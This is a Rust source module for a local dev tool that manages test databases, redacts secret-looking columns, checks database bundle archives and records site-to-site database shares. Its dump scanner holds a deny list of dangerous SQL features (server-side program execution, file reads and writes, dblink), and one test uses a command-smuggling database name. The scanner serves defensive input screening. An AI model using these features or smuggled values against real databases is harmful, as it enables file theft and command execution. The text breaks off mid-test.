//! Database sharing and testing: the pure parts.
//!
//! * throwaway test databases (`<base>_test`, `<base>_test_<N>`): naming, the
//!   refusal guard every destructive operation goes through, and the env/DSN
//!   snippets for each language;
//! * site-to-site sharing: the link records kept in `~/.paddock/db-shares.json`;
//! * portable `.paddockdb` bundles: the manifest, the tar listing check, the
//!   dump scanner and the column redaction rules.
//!
//! Nothing here talks to the daemon; `paddock db test|share|export|import`
//! (crates/paddock/src/commands/dbshare.rs) does the I/O. Design notes:
//! docs/db-sharing-and-testing.md.

use std::collections::BTreeMap;
use std::io::BufRead;
use std::path::PathBuf;

use serde::{Deserialize, Serialize};

use crate::catalog::{ServiceDef, Sql};
use crate::dbtools;

// ------------------------------------------------------------ test databases

/// The databases `paddock db test` may create, refresh or drop: `<base>_test`
/// or `<base>_test_<digits>`, with a non-empty base.
pub fn is_test_db(name: &str) -> bool {
    let stem = match name.rsplit_once("_test_") {
        Some((base, n)) if !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()) => base,
        _ => match name.strip_suffix("_test") {
            Some(base) => base,
            None => return false,
        },
    };
    !stem.is_empty() && valid_name(name)
}

/// Letters, digits and `_`, at most 63 bytes: what the daemon accepts as a
/// database name and what Postgres accepts as an identifier.
pub fn valid_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 63
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

/// The test database for `base`: `<base>_test`, or `<base>_test_<token>` for a
/// parallel worker. `token` is the digits a runner hands each worker
/// (`TEST_TOKEN` in paratest / pest, the worker index elsewhere).
pub fn test_db_name(base: &str, token: Option<&str>) -> Result<String, String> {
    if is_test_db(base) {
        return Err(format!(
            "`{base}` is already a test database; point the site at its real database"
        ));
    }
    if !valid_name(base) {
        return Err(format!(
            "`{base}` can't be a test database's base: use letters, digits and `_` only (max 63 bytes with the suffix)"
        ));
    }
    let name = match token.map(str::trim).filter(|t| !t.is_empty()) {
        None => format!("{base}_test"),
        Some(t) if t.len() <= 6 && t.bytes().all(|b| b.is_ascii_digit()) => {
            format!("{base}_test_{t}")
        }
        Some(t) => {
            return Err(format!(
                "worker token must be digits (1, 2, ...), got `{t}`"
            ))
        }
    };
    if !is_test_db(&name) {
        return Err(format!(
            "`{name}` is too long for a database name (63 bytes)"
        ));
    }
    Ok(name)
}

/// `<base>_test_1 ..= <base>_test_<n>`.
pub fn worker_names(base: &str, n: u32) -> Result<Vec<String>, String> {
    if n == 0 || n > 64 {
        return Err("--workers takes 1 to 64".into());
    }
    (1..=n)
        .map(|i| test_db_name(base, Some(&i.to_string())))
        .collect()
}

/// The refusal every destructive test operation passes through first.
pub fn require_test_db(name: &str) -> Result<(), String> {
    if is_test_db(name) {
        Ok(())
    } else {
        Err(format!(
            "refusing to touch `{name}`: `paddock db test` only manages databases ending in _test or _test_<N>"
        ))
    }
}

/// The base a test database was cloned from (`shop_test_3` -> `shop`).
pub fn test_base(name: &str) -> Option<&str> {
    if !is_test_db(name) {
        return None;
    }
    match name.rsplit_once("_test_") {
        Some((b, n)) if n.bytes().all(|c| c.is_ascii_digit()) && !n.is_empty() => Some(b),
        _ => name.strip_suffix("_test"),
    }
}

/// Env / DSN snippets for pointing a test run at `db`, one per toolchain.
pub fn test_snippets(def: &ServiceDef, port: u16, db: &str) -> Vec<(&'static str, String)> {
    let c = dbtools::connection(def, port, Some(db));
    let pg = matches!(def.sql, Some(Sql::Postgres));
    let url = c.url.clone();
    let (host, user) = (&c.host, &c.username);
    let laravel = dbtools::env_snippet(&c.env);
    let phpunit = [
        "DB_CONNECTION",
        "DB_HOST",
        "DB_PORT",
        "DB_DATABASE",
        "DB_USERNAME",
        "DB_PASSWORD",
    ]
    .iter()
    .filter_map(|k| {
        c.env
            .get(*k)
            .map(|v| format!("<env name=\"{k}\" value=\"{v}\" force=\"true\"/>"))
    })
    .collect::<Vec<_>>()
    .join("\n");
    let go = if pg {
        format!("DATABASE_URL={url}   # pgx / lib/pq")
    } else {
        format!("DATABASE_URL={user}@tcp({host}:{port})/{db}   # go-sql-driver/mysql DSN")
    };
    let py = if pg {
        format!(
            "DATABASE_URL={}",
            url.replacen("postgresql://", "postgresql+psycopg://", 1)
        )
    } else {
        format!(
            "DATABASE_URL={}",
            url.replacen("mysql://", "mysql+pymysql://", 1)
        )
    };
    vec![
        ("Laravel .env.testing", laravel),
        ("phpunit.xml / pest (inside <php>)", phpunit),
        ("Go", go),
        ("Rust sqlx", format!("DATABASE_URL={url}")),
        ("Python (SQLAlchemy / Django-style URL)", py),
        ("Node (pg / mysql2)", format!("DATABASE_URL={url}")),
    ]
}

// --------------------------------------------------------------- redaction

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Redact {
    /// A one-way hash (stays unique, stays non-null).
    Hash,
    /// A fake `user_<hash>@example.test` address.
    FakeEmail,
}

/// Does this column name look like it holds a secret or an address?
pub fn redact_kind(column: &str) -> Option<Redact> {
    let c = column.to_lowercase();
    const SECRET: [&str; 6] = ["password", "passwd", "token", "secret", "api_key", "apikey"];
    if SECRET.iter().any(|w| c.contains(w)) {
        return Some(Redact::Hash);
    }
    if c == "email"
        || c == "emails"
        || c == "email_address"
        || c.ends_with("_email")
        || c == "e_mail"
    {
        return Some(Redact::FakeEmail);
    }
    None
}

/// A text-ish column found in the catalog, with its declared length.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Col {
    /// Postgres schema; `None` for MySQL (the connected database is the namespace).
    pub schema: Option<String>,
    pub table: String,
    pub column: String,
    pub max_len: Option<u64>,
}

/// Postgres schemas the export never touches: the catalogs, toast and per-session temp schemas.
const PG_USER_SCHEMA: &str =
    "table_schema NOT IN ('pg_catalog', 'information_schema') AND left(table_schema, 3) <> 'pg_'";

/// The query that lists text columns (`schema, table, column, max length`; schema is NULL on
/// MySQL). Postgres covers every user schema and the varchar, text, char and citext types
/// (domains over them report their base type); views and generated columns are skipped since
/// they cannot be updated.
pub fn text_columns_sql(sql: Sql) -> String {
    match sql {
        Sql::Postgres => format!(
            "SELECT c.table_schema, c.table_name, c.column_name, c.character_maximum_length \
            FROM information_schema.columns c JOIN information_schema.tables t \
              ON t.table_schema = c.table_schema AND t.table_name = c.table_name AND t.table_type = 'BASE TABLE' \
            WHERE {} AND c.is_generated = 'NEVER' \
              AND (c.data_type IN ('character varying', 'text', 'character') OR c.udt_name = 'citext') \
            ORDER BY 1, 2, 3",
            PG_USER_SCHEMA.replace("table_schema", "c.table_schema")
        ),
        Sql::Mysql => "SELECT NULL, TABLE_NAME, COLUMN_NAME, CHARACTER_MAXIMUM_LENGTH FROM information_schema.COLUMNS \
            WHERE TABLE_SCHEMA = DATABASE() AND DATA_TYPE IN ('varchar', 'char', 'text', 'tinytext', 'mediumtext', 'longtext') \
            ORDER BY 2, 3"
            .into(),
    }
}

/// Every column in the database, any type or user schema: `schema, table, column`. The export
/// refuses to continue when a secret-looking name is not covered by the text-column plan.
pub fn all_columns_sql(sql: Sql) -> String {
    match sql {
        Sql::Postgres => format!(
            "SELECT table_schema, table_name, column_name FROM information_schema.columns \
            WHERE {PG_USER_SCHEMA} ORDER BY 1, 2, 3"
        ),
        Sql::Mysql => {
            "SELECT TABLE_SCHEMA, TABLE_NAME, COLUMN_NAME FROM information_schema.COLUMNS \
            WHERE TABLE_SCHEMA = DATABASE() ORDER BY 1, 2, 3"
                .into()
        }
    }
}

/// The base tables to count: `schema, table` (MySQL: the connected database's tables).
pub fn tables_sql(sql: Sql) -> String {
    match sql {
        Sql::Postgres => format!(
            "SELECT table_schema, table_name FROM information_schema.tables \
            WHERE {PG_USER_SCHEMA} AND table_type = 'BASE TABLE' ORDER BY 1, 2"
        ),
        Sql::Mysql => "SELECT TABLE_SCHEMA, TABLE_NAME FROM information_schema.TABLES \
            WHERE TABLE_SCHEMA = DATABASE() AND TABLE_TYPE = 'BASE TABLE' ORDER BY 1, 2"
            .into(),
    }
}

/// How a table is named in the bundle manifest: bare in `public` (and on MySQL),
/// `schema.table` elsewhere.
pub fn table_label(sql: Sql, schema: Option<&str>, table: &str) -> String {
    match (sql, schema) {
        (Sql::Postgres, Some(s)) if s != "public" => format!("{s}.{table}"),
        _ => table.to_string(),
    }
}

/// `"schema"."table"` (Postgres, both parts quoted) or `` `table` ``. `None` for an empty name
/// or one with a NUL, which no quoting can make safe.
pub fn qualified(sql: Sql, schema: Option<&str>, table: &str) -> Option<String> {
    let bad = |s: &str| s.is_empty() || s.contains('\0');
    if bad(table) || schema.is_some_and(bad) {
        return None;
    }
    Some(match (sql, schema) {
        (Sql::Postgres, Some(s)) => format!("{}.{}", q(sql, s), q(sql, table)),
        _ => q(sql, table),
    })
}

/// Labels of covered columns: `schema.table.column` on Postgres, `table.column` on MySQL.
fn column_label(sql: Sql, schema: Option<&str>, table: &str, column: &str) -> String {
    match (sql, schema) {
        (Sql::Postgres, Some(s)) => format!("{s}.{table}.{column}"),
        _ => format!("{table}.{column}"),
    }
}

/// Secret-looking `(schema, table, column)` rows that `redacted` (labels from [`redact_plan`])
/// did not scrub.
pub fn uncovered_secrets(
    sql: Sql,
    all: &[(String, String, String)],
    redacted: &[String],
) -> Vec<String> {
    all.iter()
        .filter(|(_, _, c)| redact_kind(c).is_some())
        .filter(|(sch, t, c)| !redacted.contains(&column_label(sql, Some(sch), t, c)))
        .map(|(sch, t, c)| format!("{sch}.{t}.{c}"))
        .collect()
}

fn q(sql: Sql, ident: &str) -> String {
    match sql {
        Sql::Postgres => format!("\"{}\"", ident.replace('"', "\"\"")),
        Sql::Mysql => format!("`{}`", ident.replace('`', "``")),
    }
}

/// The `UPDATE` that redacts one column, or `None` when the name is harmless (or the
/// identifiers cannot be quoted safely). NULLs stay NULL and values are cut to the column's
/// declared length, so no constraint can fail on the way.
pub fn redact_update(sql: Sql, col: &Col) -> Option<String> {
    let kind = redact_kind(&col.column)?;
    let table = qualified(sql, col.schema.as_deref(), &col.table)?;
    if col.column.is_empty() || col.column.contains('\0') {
        return None;
    }
    let c = q(sql, &col.column);
    let (expr, natural) = match (sql, kind) {
        (Sql::Postgres, Redact::Hash) => (format!("md5({c})"), 32),
        (Sql::Mysql, Redact::Hash) => (format!("SHA2({c}, 256)"), 64),
        (Sql::Postgres, Redact::FakeEmail) => (
            format!("'user_' || left(md5({c}), 12) || '@example.test'"),
            30,
        ),
        (Sql::Mysql, Redact::FakeEmail) => (
            format!("CONCAT('user_', LEFT(MD5({c}), 12), '@example.test')"),
            30,
        ),
    };
    let expr = match col.max_len {
        Some(n) if n < natural => format!("LEFT({expr}, {n})"),
        _ => expr,
    };
    Some(format!(
        "UPDATE {table} SET {c} = {expr} WHERE {c} IS NOT NULL"
    ))
}

/// Every redaction `UPDATE` for the given columns, plus `table.column` labels.
pub fn redact_plan(sql: Sql, cols: &[Col]) -> Vec<(String, String)> {
    cols.iter()
        .filter_map(|c| {
            redact_update(sql, c).map(|u| {
                (
                    column_label(sql, c.schema.as_deref(), &c.table, &c.column),
                    u,
                )
            })
        })
        .collect()
}

/// Name of the scratch database `export --redact` clones into.
pub const EXPORT_TMP_PREFIX: &str = "pdk_export_";

pub fn is_export_tmp(name: &str) -> bool {
    name.strip_prefix(EXPORT_TMP_PREFIX)
        .is_some_and(|r| !r.is_empty())
        && valid_name(name)
}

// ----------------------------------------------------------------- bundles

pub const BUNDLE_EXT: &str = "paddockdb";
pub const MANIFEST_FILE: &str = "manifest.json";
pub const DUMP_FILE: &str = "dump.sql";

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct TableCount {
    pub name: String,
    pub rows: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct BundleManifest {
    /// Bundle layout version; import refuses a newer one.
    pub format: u32,
    /// `postgres` | `mysql` (mariadb counts as mysql).
    pub engine: String,
    /// The server version the dump came from, for the reader's information.
    pub version: String,
    pub database: String,
    pub site: Option<String>,
    pub created: String,
    /// False for `--no-data`: the dump holds the schema only.
    pub data: bool,
    pub redacted: bool,
    /// `table.column` entries that were redacted.
    pub redacted_columns: Vec<String>,
    pub tables: Vec<TableCount>,
    pub dump_sha256: String,
}

pub const BUNDLE_FORMAT: u32 = 1;

/// A bundle holds exactly `manifest.json` and `dump.sql`, as plain files at
/// the top level. Anything else (paths, `..`, extra members) is refused before
/// a byte is extracted. `listing` is `tar -tzf` output.
pub fn check_tar_listing(listing: &str) -> Result<(), String> {
    let mut seen = Vec::new();
    for line in listing.lines().map(str::trim).filter(|l| !l.is_empty()) {
        let name = line.strip_prefix("./").unwrap_or(line);
        if name != MANIFEST_FILE && name != DUMP_FILE {
            return Err(format!("unexpected entry `{line}` in the bundle (only {MANIFEST_FILE} and {DUMP_FILE} are allowed)"));
        }
        if seen.contains(&name) {
            return Err(format!("duplicate entry `{name}` in the bundle"));
        }
        seen.push(name);
    }
    if seen.len() != 2 {
        return Err(format!(
            "not a paddock bundle: expected {MANIFEST_FILE} and {DUMP_FILE}"
        ));
    }
    Ok(())
}

/// Do the manifest's engine and the target service's engine speak the same SQL?
pub fn engine_family(engine: &str) -> Option<&'static str> {
    match engine.to_lowercase().as_str() {
        "postgres" | "postgresql" | "pgsql" => Some("postgres"),
        "mysql" | "mariadb" => Some("mysql"),
        _ => None,
    }
}

/// Lines in a dump that would run something other than plain SQL on this
/// machine: client meta-commands (`\!`, `\copy`, `\i`, `system`, `source`),
/// server-side program/file access, file import/export. Dumps from a trusted
/// colleague never contain them; a hostile bundle could. Returns the first
/// offending line number and why.
pub fn scan_dump(r: impl BufRead) -> Result<(), String> {
    scan(r, false)
}

/// The same screening for a dump only the `mysql` client will read: one lexer
/// (backslash escapes, `#` comments, backticks) and no `COPY` data blocks, so
/// quoted data in a real `mysqldump` is not mistaken for a command.
pub fn scan_mysql_dump(r: impl BufRead) -> Result<(), String> {
    scan(r, true)
}

fn scan(mut r: impl BufRead, mysql: bool) -> Result<(), String> {
    let mut buf = Vec::new();
    r.read_to_end(&mut buf)
        .map_err(|e| format!("reading dump: {e}"))?;
    // 1. Deny words on the raw text, whitespace-collapsed, comments and data included: no tokenizer
    //    to confuse (MySQL `/*! ... */` executes its body, `DO $$ ... $$` runs server-side).
    let text = String::from_utf8_lossy(&buf).to_lowercase();
    let collapse = |t: &str| t.split_whitespace().collect::<Vec<_>>().join(" ");
    let no_block = strip_block_comments(&text);
    let no_line = no_block
        .lines()
        .map(|l| {
            l.split(['#'])
                .next()
                .unwrap_or("")
                .split("--")
                .next()
                .unwrap_or("")
        })
        .collect::<Vec<_>>()
        .join("\n");
    // Whitespace-collapsed raw text; the same with /* */ comments replaced by a space; and with
    // line comments cut as well. Words the engines would still execute cannot hide behind a comment.
    // MySQL/MariaDB execute the body of `/*! ... */` and `/*M! ... */`: a reading with those wrappers removed.
    let unwrapped = {
        let mut t = text.replace("/*m!", "/*!");
        while let Some(i) = t.find("/*!") {
            let end = t[i + 3..]
                .find(|c: char| !c.is_ascii_digit())
                .map_or(t.len(), |j| i + 3 + j);
            t.replace_range(i..end, " ");
        }
        strip_block_comments(&t).replace("*/", " ")
    };
    let unwrapped_no_line = unwrapped
        .lines()
        .map(|l| {
            l.split(['#'])
                .next()
                .unwrap_or("")
                .split("--")
                .next()
                .unwrap_or("")
        })
        .collect::<Vec<_>>()
        .join("\n");
    // Every comment marker turned into a space and nothing removed: a stray `/*` in a string
    // literal can't hide text from this reading (the stripping readings above can be fooled that way).
    let markers_only = {
        let mut t = text.replace("/*m!", "/*!");
        while let Some(i) = t.find("/*!") {
            let end = t[i + 3..]
                .find(|c: char| !c.is_ascii_digit())
                .map_or(t.len(), |j| i + 3 + j);
            t.replace_range(i..end, " ");
        }
        t.replace("/*", " ").replace("*/", " ")
    };
    let markers_no_line = markers_only
        .lines()
        .map(|l| {
            l.split(['#'])
                .next()
                .unwrap_or("")
                .split("--")
                .next()
                .unwrap_or("")
        })
        .collect::<Vec<_>>()
        .join("\n");
    for v in [
        collapse(&text),
        collapse(&no_block),
        collapse(&no_line),
        collapse(&unwrapped),
        collapse(&unwrapped_no_line),
        collapse(&markers_only),
        collapse(&markers_no_line),
    ] {
        if let Some(bad) = DENY.iter().find(|d| v.contains(*d)) {
            return Err(format!("`{bad}` is not allowed in an imported dump"));
        }
    }
    // 2. Client meta-commands: scan under every combination of the lexical rules the two engines
    //    disagree on (backslash escapes, dollar quotes, `#` comments, `--` needing a space,
    //    backtick identifiers). A dump is refused if ANY reading finds a command in normal state,
    //    so a differential cannot hide one.
    if mysql {
        // escapes, no dollar quotes, `#`, `-- `, backticks.
        return scan_with(&buf, true, false, true, true, true, false);
    }
    for bits in 0..32u8 {
        scan_with(
            &buf,
            bits & 1 != 0,
            bits & 2 != 0,
            bits & 4 != 0,
            bits & 8 != 0,
            bits & 16 != 0,
            true,
        )?;
    }
    Ok(())
}

/// Replace every `/* ... */` (unterminated runs to the end) with a space.
fn strip_block_comments(t: &str) -> String {
    let mut out = String::with_capacity(t.len());
    let mut rest = t;
    while let Some(i) = rest.find("/*") {
        out.push_str(&rest[..i]);
        out.push(' ');
        rest = match rest[i + 2..].find("*/") {
            Some(j) => &rest[i + 2 + j + 2..],
            None => "",
        };
    }
    out.push_str(rest);
    out
}

/// pg_dump 17+ brackets a plain dump with `\restrict <token>` / `\unrestrict <token>`: exactly that, token alphanumeric.
fn is_restrict_line(l: &str) -> bool {
    l.strip_prefix("\\restrict ")
        .or_else(|| l.strip_prefix("\\unrestrict "))
        .is_some_and(|t| !t.is_empty() && t.chars().all(|c| c.is_ascii_alphanumeric()))
}

const DENY: [&str; 12] = [
    "from program",
    "to program",
    "into outfile",
    "into dumpfile",
    "load data",
    "load_file(",
    "pg_read_file",
    "pg_read_binary_file",
    "pg_ls_dir",
    "lo_import",
    "lo_export",
    "dblink",
];

/// One pass of a small SQL tokenizer. A backslash in normal state is a client meta-command
/// anywhere on a line. `COPY ... FROM stdin;` data is skipped up to a lone `\.`.
fn scan_with(
    buf: &[u8],
    escapes: bool,
    dollar: bool,
    hash: bool,
    dash_space: bool,
    backtick: bool,
    copy_blocks: bool,
) -> Result<(), String> {
    #[derive(PartialEq)]
    enum St {
        Normal,
        Single,
        Double,
        Backtick,
        Dollar(Vec<char>),
        Block,
        Line,
    }
    let text = String::from_utf8_lossy(buf);
    let ident = |c: char| c.is_alphanumeric() || c == '_' || !c.is_ascii(); // psql: any non-ASCII byte continues an identifier
    let mut st = St::Normal;
    let mut stmt = String::new(); // lower-cased, whitespace-collapsed text of the current statement
    let mut in_copy = false;
    for (i, line) in text.split('\n').enumerate() {
        let n = i + 1;
        if in_copy {
            if line.trim_end() == "\\." {
                in_copy = false;
            }
            continue;
        }
        let t = line.trim_start();
        // The first line of every recent mariadb-dump, exactly.
        if !copy_blocks && i == 0 && t.trim_end() == "/*M!999999\\- enable the sandbox mode */" {
            continue;
        }
        if st == St::Normal && stmt.trim().is_empty() && is_restrict_line(t.trim_end()) {
            continue;
        }
        let at_statement_start = st == St::Normal && stmt.trim().is_empty();
        let ch: Vec<char> = line.chars().collect();
        let mut k = 0;
        while k < ch.len() {
            let c = ch[k];
            let mut keep = true;
            match &st {
                St::Normal => match c {
                    '\\' => {
                        return Err(format!(
                            "line {n}: client meta-command `{}`",
                            ch[k..].iter().take(24).collect::<String>().trim_end()
                        ))
                    }
                    '\'' => st = St::Single,
                    '"' => st = St::Double,
                    '`' if backtick => st = St::Backtick,
                    '#' if hash => {
                        st = St::Line;
                        keep = false;
                    }
                    '-' if ch.get(k + 1) == Some(&'-')
                        && (!dash_space
                            || ch
                                .get(k + 2)
                                .is_none_or(|x| x.is_whitespace() || x.is_control())) =>
                    {
                        st = St::Line;
                        keep = false;
                        k += 1;
                    }
                    // MySQL/MariaDB run the body of `/*! ... */` and `/*M! ... */`,
                    // so for them it is code, not a comment.
                    '/' if !copy_blocks
                        && ch.get(k + 1) == Some(&'*')
                        && (ch.get(k + 2) == Some(&'!')
                            || (ch.get(k + 2) == Some(&'M') && ch.get(k + 3) == Some(&'!'))) =>
                    {
                        keep = false;
                        k += if ch[k + 2] == 'M' { 3 } else { 2 };
                    }
                    '/' if ch.get(k + 1) == Some(&'*') => {
                        st = St::Block;
                        keep = false;
                        k += 1;
                    }
                    '$' if dollar && (k == 0 || !ident(ch[k - 1])) => {
                        let tag: String = ch[k + 1..]
                            .iter()
                            .copied()
                            .take_while(|c| ident(*c))
                            .collect();
                        if !tag.chars().next().is_some_and(|f| f.is_ascii_digit())
                            && ch.get(k + 1 + tag.chars().count()) == Some(&'$')
                        {
                            let full: Vec<char> = format!("${tag}$").chars().collect();
                            k += full.len() - 1;
                            st = St::Dollar(full);
                        }
                    }
                    ';' => {
                        let s = stmt.trim();
                        if copy_blocks && s.starts_with("copy ") && s.ends_with("from stdin") {
                            in_copy = true;
                        }
                        stmt.clear();
                        k += 1;
                        if in_copy {
                            break;
                        }
                        continue;
                    }
                    _ => {}
                },
                St::Single => match c {
                    '\\' if escapes => k += 1,
                    '\'' if ch.get(k + 1) == Some(&'\'') => k += 1,
                    '\'' => st = St::Normal,
                    _ => {}
                },
                St::Double => match c {
                    '\\' if escapes => k += 1,
                    '"' => st = St::Normal,
                    _ => {}
                },
                St::Backtick => {
                    if c == '`' {
                        st = St::Normal
                    }
                }
                St::Dollar(tag) => {
                    if ch[k..].starts_with(tag) {
                        k += tag.len() - 1;
                        st = St::Normal;
                    }
                }
                St::Block => {
                    if c == '*' && ch.get(k + 1) == Some(&'/') {
                        k += 1;
                        st = St::Normal;
                        keep = false;
                    }
                }
                St::Line => keep = false,
            }
            if keep && st != St::Block {
                for l in c.to_lowercase() {
                    if l.is_whitespace() {
                        if !stmt.ends_with(' ') {
                            stmt.push(' ');
                        }
                    } else {
                        stmt.push(l);
                    }
                }
            }
            k += 1;
        }
        if st == St::Line {
            st = St::Normal;
        }
        if !stmt.ends_with(' ') {
            stmt.push(' ');
        }
        if at_statement_start {
            let l = t.to_lowercase();
            for w in ["system ", "source ", "! "] {
                if l.starts_with(w) {
                    return Err(format!("line {n}: client command `{}`", w.trim()));
                }
            }
        }
    }
    Ok(())
}

// ------------------------------------------------------------ site sharing

/// `.env` keys a share rewrites in the sharing site.
pub const SHARE_KEYS: [&str; 6] = [
    "DB_CONNECTION",
    "DB_HOST",
    "DB_PORT",
    "DB_DATABASE",
    "DB_USERNAME",
    "DB_PASSWORD",
];

/// The `.env` edits that make the sharer use the owner's database, from key lookups into each
/// file. A sharer that configures only `DATABASE_URL` gets just that key rewritten; otherwise
/// the `DB_*` [`SHARE_KEYS`] are written. The owner may be either shape.
pub fn share_edits(
    owner: impl Fn(&str) -> Option<String>,
    sharer: impl Fn(&str) -> Option<String>,
    engine: &str,
    port: Option<u16>,
) -> Vec<(String, String)> {
    let default_port = port.unwrap_or(if engine == "postgres" { 5432 } else { 3306 });
    let owner_url = crate::dburl::from_env(&owner).map(|(_, u)| u);
    let owner_has_parts = ["DB_CONNECTION", "DB_DATABASE"]
        .iter()
        .any(|k| owner(k).is_some());
    let val = |k: &str| owner(k).or_else(|| owner_url.as_ref().and_then(|u| u.share_value(k)));
    let sharer_has_parts = ["DB_CONNECTION", "DB_HOST", "DB_DATABASE"]
        .iter()
        .any(|k| sharer(k).is_some());
    if let (false, Some((key, _))) = (sharer_has_parts, crate::dburl::from_env(&sharer)) {
        let url = match &owner_url {
            Some(u) if !owner_has_parts => u.clone(),
            _ => crate::dburl::DbUrl {
                scheme: if engine == "postgres" {
                    "postgresql"
                } else {
                    "mysql"
                }
                .into(),
                user: val("DB_USERNAME").unwrap_or_default(),
                password: val("DB_PASSWORD").filter(|p| !p.is_empty()),
                host: val("DB_HOST").unwrap_or_else(|| "127.0.0.1".into()),
                port: val("DB_PORT")
                    .and_then(|p| p.parse().ok())
                    .or(Some(default_port)),
                database: val("DB_DATABASE").unwrap_or_default(),
                query: String::new(),
            },
        };
        return vec![(key.to_string(), url.render())];
    }
    let mut out = Vec::new();
    for k in SHARE_KEYS {
        match val(k) {
            Some(v) => out.push((k.to_string(), v)),
            None if k == "DB_HOST" => out.push((k.into(), "127.0.0.1".into())),
            None if k == "DB_PORT" => out.push((k.into(), default_port.to_string())),
            None => {}
        }
    }
    out
}

/// `sharer` uses the database that `owner` owns. `prev` holds the sharer's own
/// values for [`SHARE_KEYS`] (None = the key was absent) so `unshare` can put
/// them back. It can hold a password, so the file is private.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct ShareLink {
    pub sharer: String,
    pub owner: String,
    pub engine: String,
    pub port: Option<u16>,
    pub database: String,
    pub prev: BTreeMap<String, Option<String>>,
    pub since: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct Shares {
    #[serde(default)]
    pub links: Vec<ShareLink>,
}

impl Shares {
    pub fn path(home: Option<&str>) -> anyhow::Result<PathBuf> {
        Ok(crate::paths::paddock_dir(home)?.join("db-shares.json"))
    }

    /// Missing or unreadable file = no shares.
    pub fn load(home: Option<&str>) -> Shares {
        Self::path(home)
            .ok()
            .and_then(|p| std::fs::read_to_string(p).ok())
            .and_then(|t| serde_json::from_str(&t).ok())
            .unwrap_or_default()
    }

    pub fn save(&self, home: Option<&str>) -> anyhow::Result<()> {
        let path = Self::path(home)?;
        if let Some(dir) = path.parent() {
            std::fs::create_dir_all(dir)?;
        }
        let tmp = path.with_extension("json.tmp");
        std::fs::write(&tmp, serde_json::to_string_pretty(self)?)?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o600))?;
        }
        std::fs::rename(&tmp, &path)?;
        Ok(())
    }

    pub fn of_sharer(&self, site: &str) -> Option<&ShareLink> {
        self.links.iter().find(|l| l.sharer == site)
    }

    pub fn sharers_of(&self, owner: &str) -> Vec<&ShareLink> {
        self.links.iter().filter(|l| l.owner == owner).collect()
    }

    /// Record a link, refusing the shapes that would make `unshare` ambiguous.
    pub fn add(&mut self, link: ShareLink) -> Result<(), String> {
        if link.sharer == link.owner {
            return Err("a site can't share a database with itself".into());
        }
        if let Some(l) = self.of_sharer(&link.sharer) {
            return Err(format!(
                "`{}` already uses `{}`'s database; run `paddock db unshare {}` first",
                link.sharer, l.owner, link.sharer
            ));
        }
        if let Some(l) = self.of_sharer(&link.owner) {
            return Err(format!(
                "`{}` itself uses `{}`'s database; share with `{}` instead",
                link.owner, l.owner, l.owner
            ));
        }
        if !self.sharers_of(&link.sharer).is_empty() {
            return Err(format!(
                "other sites use `{}`'s database; unshare them first",
                link.sharer
            ));
        }
        self.links.push(link);
        Ok(())
    }

    pub fn remove(&mut self, sharer: &str) -> Option<ShareLink> {
        let i = self.links.iter().position(|l| l.sharer == sharer)?;
        Some(self.links.remove(i))
    }
}

/// What `paddock db list` appends: who shares what, with the branch warning
/// for an owner whose database follows its git branch.
pub fn share_lines(shares: &Shares, branch_aware: &dyn Fn(&str) -> bool) -> Vec<String> {
    let mut out = Vec::new();
    for l in &shares.links {
        out.push(format!(
            "shared: {} uses {} (owner {}, {})",
            l.sharer, l.database, l.owner, l.engine
        ));
        if branch_aware(&l.owner) {
            out.push(format!(
                "  warning: {} switches its database per git branch; a checkout moves data under {}",
                l.owner, l.sharer
            ));
        }
    }
    out
}

pub const BRANCH_WARNING: &str = "the owner's branch-aware switching renames/swaps this database on every git checkout, \
so the sharing site sees the data of whatever branch the owner has checked out. Run `paddock db detach <owner>` first if that is not what you want.";

#[cfg(test)]
mod tests {
    use super::*;
    use crate::catalog;

    #[test]
    fn test_db_guard() {
        for ok in [
            "shop_test",
            "shop_test_1",
            "shop_test_12",
            "a_b_test",
            "x_test_test",
            "my_test_test_3",
        ] {
            assert!(is_test_db(ok), "{ok}");
        }
        for bad in [
            "shop",
            "shop_tests",
            "_test",
            "_test_1",
            "shop_test_",
            "shop_test_x",
            "shop_test_1a",
            "test",
            "shop-test",
            "shop_test_1; DROP",
            "mysql",
            "postgres",
            "shop@main",
            "",
            "shop_testing",
            "shop_test_-1",
        ] {
            assert!(!is_test_db(bad), "{bad}");
            assert!(require_test_db(bad).is_err(), "{bad}");
        }
        assert!(require_test_db("shop_test_2").is_ok());
    }

    fn lookup(text: &str) -> impl Fn(&str) -> Option<String> {
        let env = crate::wire::EnvFile::parse(text);
        move |k| env.get(k)
    }

    fn pairs(v: &[(&str, &str)]) -> Vec<(String, String)> {
        v.iter()
            .map(|(a, b)| (a.to_string(), b.to_string()))
            .collect()
    }

    #[test]
    fn share_writes_db_keys_for_a_laravel_sharer() {
        let e = share_edits(
            lookup("DB_CONNECTION=pgsql\nDB_DATABASE=shop\nDB_USERNAME=app\n"),
            lookup("DB_CONNECTION=sqlite\n"),
            "postgres",
            Some(5433),
        );
        assert_eq!(
            e,
            pairs(&[
                ("DB_CONNECTION", "pgsql"),
                ("DB_HOST", "127.0.0.1"),
                ("DB_PORT", "5433"),
                ("DB_DATABASE", "shop"),
                ("DB_USERNAME", "app"),
            ])
        );
    }

    #[test]
    fn share_url_owner_to_laravel_sharer_decodes_the_password() {
        let e = share_edits(
            lookup("DATABASE_URL=mysql://root:p%40ss@127.0.0.1:3307/blog\n"),
            lookup("DB_CONNECTION=sqlite\n"),
            "mysql",
            Some(3307),
        );
        let get = |k: &str| e.iter().find(|(a, _)| a == k).map(|(_, v)| v.as_str());
        assert_eq!(get("DB_PASSWORD"), Some("p@ss"));
        assert_eq!(get("DB_CONNECTION"), Some("mysql"));
        assert_eq!(get("DB_DATABASE"), Some("blog"));
        assert_eq!(get("DB_PORT"), Some("3307"));
    }

    #[test]
    fn share_rewrites_only_the_url_of_a_url_only_sharer() {
        let e = share_edits(
